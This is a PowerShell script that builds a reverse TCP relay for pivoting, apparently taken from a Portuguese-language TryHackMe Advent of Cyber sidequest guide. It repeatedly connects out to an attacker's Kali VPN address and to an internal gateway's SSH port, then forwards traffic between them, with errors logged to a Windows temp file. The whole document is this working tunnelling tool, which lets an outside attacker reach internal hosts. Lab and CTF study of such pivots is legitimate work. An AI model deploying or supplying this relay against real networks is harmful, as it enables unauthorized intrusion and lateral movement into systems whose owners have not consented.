# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
param(
    [Parameter(Mandatory=$true)][string]$KaliVpnIp,
    [int]$ReversePort = 45679,
    [Parameter(Mandatory=$true)][string]$GatewayIp,
    [int]$GatewayPort = 22
)
$ErrorActionPreference = 'Stop'
$logPath = 'C:\Windows\Temp\sq10_reverse_relay.log'

while ($true) {
    $reverse = $null
    $gateway = $null
    try {
        $reverse = New-Object System.Net.Sockets.TcpClient
        $reverse.NoDelay = $true
        $reverse.Connect($KaliVpnIp, $ReversePort)

        $gateway = New-Object System.Net.Sockets.TcpClient
        $gateway.NoDelay = $true
        $gateway.Connect($GatewayIp, $GatewayPort)

        $reverseStream = $reverse.GetStream()
        $gatewayStream = $gateway.GetStream()
        $outbound = $reverseStream.CopyToAsync($gatewayStream)
        $inbound = $gatewayStream.CopyToAsync($reverseStream)
        [System.Threading.Tasks.Task]::WaitAny([System.Threading.Tasks.Task[]]@($outbound, $inbound)) | Out-Null
    }
    catch {
        [System.IO.File]::AppendAllText($logPath, (Get-Date).ToString('o') + ' ' + $_.Exception.Message + [Environment]::NewLine)
    }
    finally {
        if ($gateway) { $gateway.Close() }
        if ($reverse) { $reverse.Close() }
    }
    Start-Sleep -Milliseconds 250
}
